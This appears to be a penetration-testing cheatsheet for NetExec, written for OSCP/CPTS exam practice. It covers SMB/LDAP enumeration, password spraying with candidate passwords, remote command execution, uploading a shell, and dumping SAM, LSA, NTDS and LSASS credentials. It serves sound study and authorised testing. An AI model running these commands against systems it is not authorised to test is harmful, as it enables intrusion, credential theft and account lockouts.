# NetExec (nxc) — Cheatsheet

NetExec (`nxc`) tests credentials and enumerates Windows/AD services **across many hosts at once**: one command can tell you on which machines a password works, whether you're admin there, and what shares, users and policy each one exposes. It's the successor to CrackMapExec (`crackmapexec`/`cme`, now archived): same syntax, use `nxc`.

Related: [[enumeration]] (SMB section) · [[credentials]] · [[0.2 breaching]] (spraying) · [[0.3 enumeration]] · [[0.8 lateral_movement]] · [[impacket]]

> **Contents** [[#1. Syntax|§1 Syntax]] · [[#2. Authentication Options|§2 Auth]] · [[#3. Reading the Output|§3 Output]] · [[#4. SMB|§4 SMB]] · [[#5. Other Protocols|§5 Other protocols]] · [[#6. Password Spraying — the Safe Way|§6 Spraying]] · [[#7. Modules|§7 Modules]] · [[#8. Logs & the Results Database|§8 Logs / nxcdb]] · [[#Exam Tips (CPTS / OSCP)|Exam Tips]]

> **📚 Source** — [NetExec wiki](https://www.netexec.wiki/) (every protocol, flag and module). Flags change between versions — check `nxc <protocol> -h`.

> **⚠️ OSCP restrictions (from the official [OSCP+ Exam Guide](https://help.offsec.com/hc/en-us/articles/360040165632-OSCP-Exam-Guide))** The guide doesn't name NetExec — what matters is whether a _feature_ hits one of its restrictions:
> 
> - **Spoofing** (IP, ARP, DNS, NBNS…) — anything that depends on poisoning is out, including relay workflows that need Responder poisoning.
> - **Automatic exploitation** — no module that exploits a vulnerability for you.
> - **Mass vulnerability scanning** — don't sweep subnets with vulnerability-check modules.
> - **Metasploit: one machine only** — anything that launches Meterpreter counts toward it.
> - **Commercial tools** and **AI chatbots** are banned too.
> - **"Features in other tools"** that use any of the above are also restricted.
> 
> Credential testing, enumeration, and running commands with valid credentials are standard use. OffSec won't comment on specific tools — re-read the guide before booking, and check any module with `--options` before running it. **CPTS:** no comparable tool restrictions known.

---

## 1. Syntax

```bash
nxc <protocol> <target(s)> -u <user(s)> -p <password(s)> [options]
```

|Part|Examples|
|---|---|
|Protocol|`smb` · `winrm` · `rdp` · `mssql` · `ldap` · `ssh` · `ftp` · `wmi` · `vnc` · `nfs`|
|Targets|`10.129.2.28` · `10.129.2.0/24` · `10.129.2.1-50` · `hosts.txt` (one per line)|
|Users / passwords|a single value, or a **file** of values: `-u users.txt -p passwords.txt`|

Run **attacker-side**. Results are also saved automatically (see §8).

---

## 2. Authentication Options

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc smb T -u '' -p ''                        # null session
nxc smb T -u 'guest' -p ''                   # guest account
nxc smb T -u bob -p 'Passw0rd!'              # domain user (domain auto-detected)
nxc smb T -u bob -p 'Passw0rd!' -d inlanefreight.local   # domain set explicitly
nxc smb T -u Administrator -p 'Passw0rd!' --local-auth   # LOCAL account, not domain
nxc smb T -u Administrator -H <NT_hash>      # pass-the-hash (NT, or LM:NT) — full PtH workflow → 0.8 lateral_movement
nxc smb T -u bob -p 'Passw0rd!' -k           # Kerberos (needs hostnames, not IPs)
nxc smb T --use-kcache                       # Kerberos ticket from KRB5CCNAME
```

> **`--local-auth` matters.** Without it, `Administrator` means the **domain** Administrator. With it, it means each machine's own local Administrator — the account reused across workstations that pass-the-hash spraying targets.

> **Quote passwords** in single quotes — `!`, `$` and `&` are special to your shell.

### Lists: brute force vs paired

|Option|Behaviour|
|---|---|
|`-u users.txt -p passwords.txt`|Tries **every** password for **every** user (lockout risk)|
|`--no-bruteforce`|Pairs line 1 with line 1, line 2 with line 2… (test known `user:pass` pairs)|
|`--continue-on-success`|Keep going after the first valid login (default: stop per host)|

> **Brute-forcing Windows services:** use `nxc` instead of Hydra for SMB/WinRM: old Hydra fails on SMBv3 (`invalid reply`) and has no WinRM module. `nxc winrm T -u users.txt -p passwords.txt --continue-on-success` → a `(Pwn3d!)` hit = log in with `evil-winrm`.

---

## 3. Reading the Output

```
SMB  10.129.14.128  445  DEVSMB  [*] Windows 6.1 Build 0 (name:DEVSMB) (domain:) (signing:False) (SMBv1:False)
SMB  10.129.14.128  445  DEVSMB  [+] inlanefreight.local\bob:Passw0rd!
SMB  10.129.14.130  445  WS01    [+] inlanefreight.local\bob:Passw0rd! (Pwn3d!)
SMB  10.129.14.131  445  WS02    [-] inlanefreight.local\bob:Passw0rd! STATUS_LOGON_FAILURE
```

|You see|Meaning|
|---|---|
|`[*]` banner line|Host info: OS, hostname, domain, **signing** (False = relayable), **SMBv1**|
|`[+]`|Credentials valid|
|`[+] … (Pwn3d!)`|Valid **and** you're admin there — SMB/WMI: local admin, can run commands · WinRM: can run commands · MSSQL: sysadmin|
|`[-] STATUS_LOGON_FAILURE`|Wrong password (or user doesn't exist)|
|`STATUS_ACCOUNT_LOCKED_OUT`|**Locked** — stop spraying that account|
|`STATUS_PASSWORD_EXPIRED` / `STATUS_PASSWORD_MUST_CHANGE`|Password is **right** but must be changed — still a finding; it can be reset with `smbpasswd`/`changepasswd.py`|
|`STATUS_ACCOUNT_DISABLED`|Right password, disabled account|

---

## 4. SMB

### Recon a whole subnet in one line

```bash
nxc smb 10.129.2.0/24                                    # every SMB host: name, OS, domain, signing
nxc smb 10.129.2.0/24 --gen-relay-list relay.txt         # hosts with signing NOT required → relay targets
```

### Enumeration

```bash
nxc smb T -u '' -p '' --shares                     # shares + READ/WRITE (null session)
nxc smb T -u bob -p 'P@ss' --shares --filter-shares READ WRITE
nxc smb T -u bob -p 'P@ss' --users                 # domain users (with descriptions)
nxc smb T -u bob -p 'P@ss' --groups                # domain groups
nxc smb T -u bob -p 'P@ss' --local-groups          # local groups on the host
nxc smb T -u '' -p '' --pass-pol                   # password + LOCKOUT policy ← before any spraying
nxc smb T -u '' -p '' --rid-brute                  # users by RID cycling (works when --users doesn't)
nxc smb T -u bob -p 'P@ss' --loggedon-users        # who's logged in (admin targets for lateral movement)
nxc smb T -u bob -p 'P@ss' --sessions              # active SMB sessions
nxc smb T -u bob -p 'P@ss' --disks
```

### Files

```bash
nxc smb T -u bob -p 'P@ss' -M spider_plus                          # index every readable file (JSON in ~/.nxc/modules/)
nxc smb T -u bob -p 'P@ss' -M spider_plus -o DOWNLOAD_FLAG=True    # …and download them
nxc smb T -u bob -p 'P@ss' --spider Shared --pattern pass,cred,.kdbx  # search one share: file NAMES containing these
nxc smb T -u bob -p 'P@ss' --spider Shared --content --pattern passw   # …file CONTENTS instead (add --content)
nxc smb T -u bob -p 'P@ss' --spider Shared --regex '\.(config|ini|ps1)$' # …file names by regex
nxc smb T -u bob -p 'P@ss' --share Shared --get-file 'notes\creds.txt' creds.txt
nxc smb T -u bob -p 'P@ss' --share Shared --put-file shell.exe 'shell.exe'
```

Share credential hunting (what to search for, MANSPIDER, Snaffler) → [[credentials]] §1 _Network shares_.

### Command execution (needs `Pwn3d!`)

```bash
nxc smb T -u Administrator -p 'P@ss' -x 'whoami'           # cmd.exe
nxc smb T -u Administrator -p 'P@ss' -X 'Get-Process'      # PowerShell
nxc smb T -u Administrator -p 'P@ss' -x 'whoami' --exec-method smbexec   # wmiexec | smbexec | atexec | mmcexec
```

For an interactive shell instead, use `psexec.py` / `wmiexec.py` / `evil-winrm` → [[0.8 lateral_movement]].

### Credential dumping (needs `Pwn3d!`)

```bash
nxc smb T -u Administrator -p 'P@ss' --sam         # local SAM hashes
nxc smb T -u Administrator -p 'P@ss' --lsa         # LSA secrets + cached domain creds (DCC2)
nxc smb DC -u Administrator -p 'P@ss' --ntds       # every domain hash — DOMAIN CONTROLLER only
nxc smb T -u Administrator -p 'P@ss' -M lsassy     # credentials from LSASS memory
```

Which hashes you can pass vs only crack → [[credentials]] (NT = pass; DCC2 = crack only). More on each store → [[0.7 cred_harvesting]].

---

## 5. Other Protocols

|Protocol|Port|Key commands|`Pwn3d!` means|
|---|---|---|---|
|`winrm`|5985/5986|`nxc winrm T -u bob -p 'P@ss'` · `-x 'whoami'`|You can get a shell → `evil-winrm`|
|`rdp`|3389|`nxc rdp T -u bob -p 'P@ss'` · `--screenshot`|Valid RDP login|
|`mssql`|1433|`-q 'SELECT name FROM sys.databases'` · `-x 'whoami'` (xp_cmdshell) · add `--local-auth` for SQL logins|sysadmin|
|`ldap`|389/636|see below|Domain admin|
|`ssh`|22|`nxc ssh T -u users.txt -p 'P@ss'` · `-x 'id'`|Root / sudo|
|`ftp`|21|`nxc ftp T -u anonymous -p '' --ls`|—|
|`wmi`|135|`nxc wmi T -u bob -p 'P@ss' -x 'whoami'`|Local admin|

### LDAP — quick AD wins (against a domain controller)

```bash
nxc ldap DC -u bob -p 'P@ss' --users                       # users + descriptions
nxc ldap DC -u bob -p 'P@ss' --asreproast asrep.txt        # AS-REP hashes → hashcat -m 18200
nxc ldap DC -u bob -p 'P@ss' --kerberoasting kerb.txt      # TGS hashes   → hashcat -m 13100
nxc ldap DC -u bob -p 'P@ss' --bloodhound --collection All --dns-server <DC_IP>   # BloodHound data
nxc ldap DC -u users.txt -p '' --asreproast asrep.txt      # no password needed for AS-REP
```

Crack them → [[hashcat]] (`-m 18200` AS-REP · `-m 13100` Kerberoast).

What to do with each result → [[0.5 exploitation]].

---

## 6. Password Spraying — the Safe Way

Spraying = **one** password against **many** users, instead of many passwords against one user, to stay under the lockout threshold.

```bash
# 1. Check the lockout policy FIRST
nxc smb DC -u '' -p '' --pass-pol           # or with any valid creds
#   "Account Lockout Threshold: 5"  → stay at ≤ 3–4 attempts per user per observation window
#   "None"                          → no lockout

# 2. Build users.txt (--users, --rid-brute, kerbrute, OSINT) → [[0.2 breaching]]

# 3. Spray ONE password, report every hit
nxc smb DC -u users.txt -p 'Winter2026!' --continue-on-success | grep '[+]'

# 4. Wait out the observation window before the next password

# 5. Found creds? Where else do they work?
nxc smb 10.129.2.0/24 -u bob -p 'Winter2026!'
nxc winrm 10.129.2.0/24 -u bob -p 'Winter2026!'

# Local admin hash reused across machines?
nxc smb 10.129.2.0/24 -u Administrator -H <NT_hash> --local-auth
```

Good spray candidates: `Season+Year!` (`Autumn2026!`), `Company+123`, `Welcome1`, `Password1`, the company name with a digit and symbol.

> ⚠️ **Lockouts are the fastest way to wreck an engagement or an exam network.** Always check `--pass-pol`, and on real tests agree the spraying rate with the client.

---

## 7. Modules

```bash
nxc smb -L                                   # list SMB modules
nxc smb -M <module> --options                # what a module needs
nxc smb T -u bob -p 'P@ss' -M <module> -o KEY=value
```

|Module|Protocol|Use|
|---|---|---|
|`spider_plus`|smb|Index/download every readable file|
|`lsassy`|smb|Dump LSASS credentials|
|`gpp_password`|smb|Passwords in old Group Policy Preferences (SYSVOL)|
|`zerologon`|smb|Check CVE-2020-1472 (**check only** — don't exploit on real tests) · ⛔ **not for OSCP** (vulnerability check/exploit)|
|`webdav`|smb|WebClient running? (coercion/relay prerequisite)|
|`adcs`|ldap|Find AD Certificate Services|

---

## 8. Logs & the Results Database

Every result is saved, so you don't lose a valid credential that scrolled past.

```bash
ls ~/.nxc/logs/                              # per-run logs (also dumped hashes, spider_plus output)
nxcdb                                        # interactive database of hosts + creds
#   nxcdb> proto smb
#   nxcdb> creds                             # every valid credential found
#   nxcdb> hosts
nxc smb T -u bob -p 'P@ss' --log run.txt     # also write this run to a file
```

---

## Exam Tips (CPTS / OSCP)

- **Start every internal network with `nxc smb <subnet>/24`** — instant map of hostnames, OS, domain and signing.
- **`--pass-pol` before any spray.** Lockout = lost access.
- **`(Pwn3d!)` is the key word** — that's where you can execute and dump.
- **`--local-auth`** for local accounts; leave it off for domain accounts.
- **Every new credential → spray it across the subnet** on `smb`, `winrm`, `rdp`, `mssql`.
- **`--rid-brute`** when `--users` returns nothing.
- **Check `nxcdb creds`** before saying "I have no credentials".
- **Confirm by hand** before it goes in a report: show the `smbclient`/`evil-winrm` session, not just the nxc line.